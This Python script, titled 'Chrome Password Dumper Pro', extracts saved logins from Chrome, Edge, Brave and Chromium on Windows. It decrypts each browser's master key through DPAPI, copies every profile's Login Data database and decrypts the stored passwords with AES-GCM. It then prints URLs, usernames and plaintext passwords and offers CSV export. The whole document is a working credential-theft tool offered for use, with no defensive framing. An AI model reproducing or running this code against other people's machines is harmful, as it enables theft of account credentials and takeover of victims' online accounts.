#!/usr/bin/env python3
"""
Enhanced Chrome Password Dumper
Supports Chrome, Edge, Brave, Chromium with detailed output and CSV export
"""

import os
import sys
import json
import sqlite3
import shutil
import csv
import base64
import logging
from pathlib import Path
from typing import List, Dict, Optional, Tuple
from datetime import datetime
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import win32crypt
from Crypto.Cipher import AES
import psutil

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(message)s')
logger = logging.getLogger(__name__)

class ChromePasswordDumper:
    def __init__(self):
        self.browsers = {
            'chrome': {
                'name': 'Google Chrome',
                'local_state': os.path.join(os.environ['LOCALAPPDATA'], 'Google', 'Chrome', 'User Data', 'Local State'),
                'profiles': ['Default'] + [f'Profile {i}' for i in range(1, 10)]
            },
            'edge': {
                'name': 'Microsoft Edge', 
                'local_state': os.path.join(os.environ['LOCALAPPDATA'], 'Microsoft', 'Edge', 'User Data', 'Local State'),
                'profiles': ['Default'] + [f'Profile {i}' for i in range(1, 10)]
            },
            'brave': {
                'name': 'Brave Browser',
                'local_state': os.path.join(os.environ['LOCALAPPDATA'], 'BraveSoftware', 'Brave-Browser', 'User Data', 'Local State'),
                'profiles': ['Default'] + [f'Profile {i}' for i in range(1, 10)]
            },
            'chromium': {
                'name': 'Chromium',
                'local_state': os.path.join(os.environ['LOCALAPPDATA'], 'Chromium', 'User Data', 'Local State'),
                'profiles': ['Default'] + [f'Profile {i}' for i in range(1, 10)]
            }
        }
        
        self.results = []
        self.master_key = None

    def print_banner(self):
        """Display a stylish banner"""
        banner = """
╔════════════════════════════════════════════════════════════════╗
║                  CHROME PASSWORD DUMPER PRO                   ║
║              Advanced Browser Credential Extractor            ║
╚════════════════════════════════════════════════════════════════╝
"""
        print(banner)

    def check_browser_processes(self) -> bool:
        """Check if any browser processes are running"""
        browser_processes = ['chrome.exe', 'msedge.exe', 'brave.exe', 'chromium.exe']
        running_browsers = []
        
        for proc in psutil.process_iter(['name']):
            try:
                if proc.info['name'].lower() in browser_processes:
                    running_browsers.append(proc.info['name'])
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                continue
        
        if running_browsers:
            logger.warning(f"⚠️  Browser processes detected: {', '.join(set(running_browsers))}")
            logger.warning("   For best results, close all browser instances before running this tool.")
            response = input("   Continue anyway? (y/N): ").lower()
            return response == 'y'
        return True

    def get_encryption_key(self, browser_key: str) -> Optional[bytes]:
        """Extract the master encryption key from browser's Local State"""
        try:
            local_state_path = self.browsers[browser_key]['local_state']
            
            if not os.path.exists(local_state_path):
                logger.error(f"❌ Local State not found: {local_state_path}")
                return None

            with open(local_state_path, 'r', encoding='utf-8') as f:
                local_state = json.load(f)

            # Get encrypted key from os_crypt
            encrypted_key = base64.b64decode(local_state['os_crypt']['encrypted_key'])
            # Remove DPAPI prefix
            encrypted_key = encrypted_key[5:]
            
            # Decrypt using DPAPI
            self.master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
            
            logger.info(f"🔑 Successfully extracted master encryption key")
            return self.master_key
            
        except Exception as e:
            logger.error(f"❌ Failed to get encryption key: {str(e)}")
            return None

    def decrypt_password(self, encrypted_password: bytes, key: bytes) -> Optional[str]:
        """Decrypt password using AES-GCM"""
        try:
            if not encrypted_password:
                return None

            # Chrome v80+ encryption (AES-GCM)
            if encrypted_password.startswith(b'v10') or encrypted_password.startswith(b'v11'):
                # Extract components
                nonce = encrypted_password[3:15]
                ciphertext = encrypted_password[15:-16]
                tag = encrypted_password[-16:]
                
                if len(nonce) == 0:
                    logger.warning("⚠️  Empty nonce detected in encrypted password")
                    return None
                
                # Create cipher and decrypt
                cipher = AES.new(key, AES.MODE_GCM, nonce)
                decrypted_password = cipher.decrypt_and_verify(ciphertext, tag)
                return decrypted_password.decode('utf-8')
                
            else:
                # Try DPAPI decryption (older Chrome versions)
                try:
                    return win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode('utf-8')
                except Exception:
                    logger.warning("⚠️  Failed to decrypt with DPAPI")
                    return None
                    
        except Exception as e:
            logger.warning(f"⚠️  Decryption failed: {str(e)}")
            return None

    def extract_passwords_from_profile(self, browser_key: str, profile: str) -> List[Dict]:
        """Extract passwords from a specific browser profile"""
        passwords = []
        
        try:
            browser_info = self.browsers[browser_key]
            profile_path = os.path.join(os.path.dirname(browser_info['local_state']), profile, 'Login Data')
            
            if not os.path.exists(profile_path):
                return passwords

            # Create temporary copy to avoid database locks
            temp_db = f"temp_{browser_key}_{profile.replace(' ', '_')}.db"
            shutil.copy2(profile_path, temp_db)

            # Connect to database
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            
            # Query for saved passwords
            cursor.execute("""
                SELECT origin_url, username_value, password_value, date_created, date_last_used 
                FROM logins 
                ORDER BY date_last_used DESC
            """)
            
            for row in cursor.fetchall():
                url, username, encrypted_password, date_created, date_last_used = row
                
                if not url or not encrypted_password:
                    continue
                
                # Decrypt the password
                decrypted_password = self.decrypt_password(encrypted_password, self.master_key)
                
                if decrypted_password:
                    # Convert Chrome timestamps to readable dates
                    created_date = self.chrome_time_to_datetime(date_created) if date_created else "Unknown"
                    last_used = self.chrome_time_to_datetime(date_last_used) if date_last_used else "Never"
                    
                    password_data = {
                        'browser': browser_info['name'],
                        'profile': profile,
                        'url': url,
                        'username': username or 'N/A',
                        'password': decrypted_password,
                        'created': created_date,
                        'last_used': last_used,
                        'strength': self.password_strength(decrypted_password)
                    }
                    passwords.append(password_data)
            
            conn.close()
            os.remove(temp_db)
            
        except Exception as e:
            logger.error(f"❌ Error extracting from {profile}: {str(e)}")
        
        return passwords

    def chrome_time_to_datetime(self, chrome_timestamp: int) -> str:
        """Convert Chrome timestamp to readable datetime"""
        if not chrome_timestamp:
            return "Unknown"
        
        try:
            # Chrome timestamp is microseconds since January 1, 1601
            seconds_since_1601 = chrome_timestamp / 1000000
            # Convert to seconds since Unix epoch (January 1, 1970)
            unix_epoch = seconds_since_1601 - 11644473600
            dt = datetime.fromtimestamp(unix_epoch)
            return dt.strftime("%Y-%m-%d %H:%M:%S")
        except:
            return "Invalid Date"

    def password_strength(self, password: str) -> str:
        """Simple password strength assessment"""
        if not password:
            return "Empty"
        
        length = len(password)
        has_upper = any(c.isupper() for c in password)
        has_lower = any(c.islower() for c in password)
        has_digit = any(c.isdigit() for c in password)
        has_special = any(not c.isalnum() for c in password)
        
        score = 0
        if length >= 8: score += 1
        if length >= 12: score += 1
        if has_upper and has_lower: score += 1
        if has_digit: score += 1
        if has_special: score += 1
        
        if score >= 4: return "Strong"
        if score >= 3: return "Medium"
        return "Weak"

    def display_results(self):
        """Display results in a formatted table"""
        if not self.results:
            logger.info("❌ No passwords found.")
            return

        # Group by browser
        browsers_data = {}
        for result in self.results:
            browser = result['browser']
            if browser not in browsers_data:
                browsers_data[browser] = []
            browsers_data[browser].append(result)

        total_passwords = len(self.results)
        
        print(f"\n{'='*80}")
        print(f"📊 EXTRACTION SUMMARY - {total_passwords} PASSWORDS FOUND")
        print(f"{'='*80}")
        
        for browser, data in browsers_data.items():
            print(f"\n🎯 {browser.upper()} - {len(data)} passwords")
            print("-" * 80)
            
            # Display first few entries for each browser
            for i, entry in enumerate(data[:5], 1):
                print(f"  {i:2d}. {entry['url'][:50]:50} | {entry['username'][:20]:20} | {entry['password']}")
            
            if len(data) > 5:
                print(f"  ... and {len(data) - 5} more entries")

        # Statistics
        strong_pw = sum(1 for r in self.results if r['strength'] == 'Strong')
        weak_pw = sum(1 for r in self.results if r['strength'] == 'Weak')
        
        print(f"\n📈 STATISTICS:")
        print(f"   • Strong passwords: {strong_pw}")
        print(f"   • Weak passwords: {weak_pw}")
        print(f"   • Unique domains: {len(set(r['url'] for r in self.results))}")

    def save_to_csv(self, filename: str = None):
        """Save results to CSV file"""
        if not self.results:
            logger.warning("⚠️  No data to save.")
            return

        if not filename:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"chrome_passwords_{timestamp}.csv"

        try:
            with open(filename, 'w', newline='', encoding='utf-8') as csvfile:
                fieldnames = ['browser', 'profile', 'url', 'username', 'password', 'created', 'last_used', 'strength']
                writer = csv.DictWriter(csvfile, fieldnames=fieldnames)
                
                writer.writeheader()
                for result in self.results:
                    writer.writerow(result)
            
            logger.info(f"💾 Results saved to: {filename}")
            
        except Exception as e:
            logger.error(f"❌ Failed to save CSV: {str(e)}")

    def dump_browser_passwords(self, browser_key: str) -> bool:
        """Main function to dump passwords for a specific browser"""
        if browser_key not in self.browsers:
            logger.error(f"❌ Unsupported browser: {browser_key}")
            return False

        browser_info = self.browsers[browser_key]
        logger.info(f"\n🔍 Scanning {browser_info['name']}...")

        # Get encryption key
        if not self.get_encryption_key(browser_key):
            return False

        # Extract from all profiles
        total_passwords = 0
        for profile in browser_info['profiles']:
            logger.info(f"   Scanning profile: {profile}")
            profile_passwords = self.extract_passwords_from_profile(browser_key, profile)
            
            if profile_passwords:
                self.results.extend(profile_passwords)
                total_passwords += len(profile_passwords)
                logger.info(f"   ✅ Found {len(profile_passwords)} passwords")

        return total_passwords > 0

    def dump_all_browsers(self):
        """Dump passwords from all supported browsers"""
        successful_dumps = 0
        
        for browser_key in self.browsers.keys():
            if self.dump_browser_passwords(browser_key):
                successful_dumps += 1

        return successful_dumps

def main():
    dumper = ChromePasswordDumper()
    dumper.print_banner()
    
    # Check for running browsers
    if not dumper.check_browser_processes():
        logger.info("👋 Exiting...")
        return
    
    print("\n🌐 Supported Browsers:")
    print("   1. Chrome")
    print("   2. Edge") 
    print("   3. Brave")
    print("   4. Chromium")
    print("   5. All Browsers")
    
    try:
        choice = input("\n🎯 Select browser (1-5): ").strip()
        
        if choice == '1':
            dumper.dump_browser_passwords('chrome')
        elif choice == '2':
            dumper.dump_browser_passwords('edge')
        elif choice == '3':
            dumper.dump_browser_passwords('brave')
        elif choice == '4':
            dumper.dump_browser_passwords('chromium')
        elif choice == '5':
            dumper.dump_all_browsers()
        else:
            logger.error("❌ Invalid choice")
            return
        
        # Display results
        dumper.display_results()
        
        # Save to CSV
        save_csv = input("\n💾 Save to CSV file? (y/N): ").lower()
        if save_csv == 'y':
            filename = input("   Enter filename (or press Enter for auto-generated): ").strip()
            dumper.save_to_csv(filename if filename else None)
            
        logger.info("\n✅ Extraction completed!")
        
    except KeyboardInterrupt:
        logger.info("\n👋 Operation cancelled by user")
    except Exception as e:
        logger.error(f"❌ Unexpected error: {str(e)}")

if __name__ == "__main__":
    main()
